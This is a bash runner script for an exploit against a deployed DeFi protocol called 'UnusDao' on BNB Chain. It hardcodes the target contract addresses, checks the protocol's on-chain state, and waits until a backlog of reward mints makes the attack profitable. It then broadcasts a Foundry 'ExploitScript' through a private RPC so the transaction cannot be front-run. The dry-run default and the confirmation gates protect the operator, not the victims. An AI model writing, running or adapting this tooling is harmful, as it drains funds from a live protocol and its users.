#!/usr/bin/env bash
set -euo pipefail

# EX-430 UnusDao guarded runner. Default is DRY-RUN simulation only; never broadcasts by default.
# Usage: ./run.sh [status|dry-run|--broadcast]
# Env: RPC_URL (required); PRIVATE_KEY (broadcast only, read by Foundry cheatcode);
#      CONFIRM_BROADCAST=YES + PRIVATE_RPC_URL (required for --broadcast);
#      MIN_BACKLOG (default 3186); FORK_BLOCK (optional for dry-run reproduction).

MODE="${1:-dry-run}"
HERE="$(cd "$(dirname "$0")" && pwd)"
CHAIN_ID="56"
UDO="0xB91Ec4F9D7D12A1aC145A7Ae3b78AFb45856C9c8"
STAKING="0xC34AF465Aac5928afec7e3642BD8Ca7873a7F2b2"
DISTRIBUTOR="0x9788E7Cbd9Ae8138D0EEE170ecBb67B09dcb0573"
TREASURY="0x01CDdb5C0986B8521F93A9A5C6d84D6994a82742"
PAIR1="0x1F9E3432a89E53dA95AC85c76CCb129841166e69"
PAIR2="0x364952dC20b5720b7fd3e73141cF6A85d9af8643"
BUSD="0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56"
IMPL_SLOT="0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc"
EXPECTED_IMPL="0x55a615bc01cf6be93db8879fcc1d77953edf5b35"
MIN_BACKLOG_DEFAULT="${MIN_BACKLOG:-3186}"

usage() {
  cat <<EOF
Usage: $0 [status|dry-run|--broadcast]
Default mode is DRY-RUN (forge script simulation only; no PRIVATE_KEY needed, no tx sent).
Env: RPC_URL (required everywhere), FORK_BLOCK (optional dry-run pin),
     PRIVATE_KEY (only with --broadcast; read from env by Foundry, never printed),
     PRIVATE_RPC_URL + CONFIRM_BROADCAST=YES (only with --broadcast),
     MIN_BACKLOG (default 3186 = fork-verified first all-in net >= \$5 at 0.05 gwei).
EOF
}

if [[ "${MODE}" == "--help" || "${MODE}" == "-h" ]]; then usage; exit 0; fi
if [[ -z "${RPC_URL:-}" ]]; then echo "ABORT: RPC_URL env not set" >&2; exit 2; fi
RPC_CHAIN="$(cast chain-id --rpc-url "$RPC_URL")"
if [[ "$RPC_CHAIN" != "$CHAIN_ID" ]]; then echo "ABORT: RPC_URL chain id $RPC_CHAIN != $CHAIN_ID" >&2; exit 3; fi

preflight() {
  local block next len backlog impl rewards pair1 pair2
  block="$(cast block-number --rpc-url "$RPC_URL")"
  next="$(cast call "$DISTRIBUTOR" 'nextEpochBlock()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
  len="$(cast call "$DISTRIBUTOR" 'epochLength()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
  impl="0x$(cast storage "$TREASURY" "$IMPL_SLOT" --rpc-url "$RPC_URL" | sed 's/^0x//' | cut -c25-64)"
  rewards="$(cast call "$TREASURY" 'isRewardManager(address)(bool)' "$DISTRIBUTOR" --rpc-url "$RPC_URL")"
  pair1="$(cast call "$PAIR1" 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL" | head -2 | tr '\n' '/' )"
  pair2="$(cast call "$PAIR2" 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL" | head -2 | tr '\n' '/')"
  backlog="$(python3 - "$block" "$next" "$len" <<'PY'
import sys
b=int(sys.argv[1]); n=int(sys.argv[2]); l=int(sys.argv[3])
print(0 if b<n else (b-n)//l+1)
PY
)"
  echo "chain=56 block=$block nextEpochBlock=$next epochLength=$len backlog_mints=$backlog"
  echo "treasury_impl=${impl,,} isRewardManager=$rewards"
  echo "pair1_reserves_udo_busd=$pair1"
  echo "pair2_reserves_udo_busd=$pair2"
  if [[ "${impl,,}" != "$EXPECTED_IMPL" ]]; then echo "ABORT: Treasury implementation changed from 0x55A6..." >&2; exit 4; fi
  if [[ "$rewards" != "true" ]]; then echo "ABORT: Distributor is no longer rewardManager" >&2; exit 4; fi
  if [[ "$len" != "9600" ]]; then echo "ABORT: unexpected epochLength $len" >&2; exit 4; fi
  BACKLOG="$backlog"
}

if [[ "$MODE" == "status" ]]; then
  BACKLOG=""
  preflight
  echo "backlog_mints=$BACKLOG status only; no transaction built or broadcast"
  exit 0
fi

if [[ "$MODE" != "dry-run" && "$MODE" != "--broadcast" ]]; then usage; exit 2; fi

BACKLOG=""
preflight

if [[ "$MODE" == "--broadcast" ]]; then
  if [[ "${CONFIRM_BROADCAST:-}" != "YES" ]]; then echo "ABORT: --broadcast requires CONFIRM_BROADCAST=YES" >&2; exit 5; fi
  if [[ -z "${PRIVATE_KEY:-}" ]]; then echo "ABORT: --broadcast requires PRIVATE_KEY in env" >&2; exit 6; fi
  if [[ -z "${PRIVATE_RPC_URL:-}" ]]; then echo "ABORT: --broadcast requires PRIVATE_RPC_URL (private mempool/route)" >&2; exit 7; fi
  PRIV_CHAIN="$(cast chain-id --rpc-url "$PRIVATE_RPC_URL")"
  if [[ "$PRIV_CHAIN" != "$CHAIN_ID" ]]; then echo "ABORT: PRIVATE_RPC_URL chain id $PRIV_CHAIN != $CHAIN_ID" >&2; exit 3; fi
  MINB="${MIN_BACKLOG:-$MIN_BACKLOG_DEFAULT}"
  python3 - "$BACKLOG" "$MINB" <<'PY'
import sys
b=int(sys.argv[1]); m=int(sys.argv[2])
if b < m:
    print(f"ABORT: maturity gate not reached: backlog_mints={b} < MIN_BACKLOG={m}. Wait/re-run status.", file=sys.stderr)
    sys.exit(8)
print(f"preflight OK: backlog_mints={b} >= MIN_BACKLOG={m}")
PY
  echo "BROADCASTING exploit via private RPC (deploy UnusDaoExploit + run)..."
  cd "$HERE"
  forge script "$HERE/script/Exploit.s.sol:ExploitScript" --rpc-url "$PRIVATE_RPC_URL" --broadcast -vv
else
  echo "DRY-RUN simulation only (no broadcast; no key required)."
  cd "$HERE"
  if [[ -n "${FORK_BLOCK:-}" ]]; then
    forge script "$HERE/script/Exploit.s.sol:ExploitScript" --rpc-url "$RPC_URL" --fork-block-number "$FORK_BLOCK" -vv
  else
    forge script "$HERE/script/Exploit.s.sol:ExploitScript" --rpc-url "$RPC_URL" -vv
  fi
fi
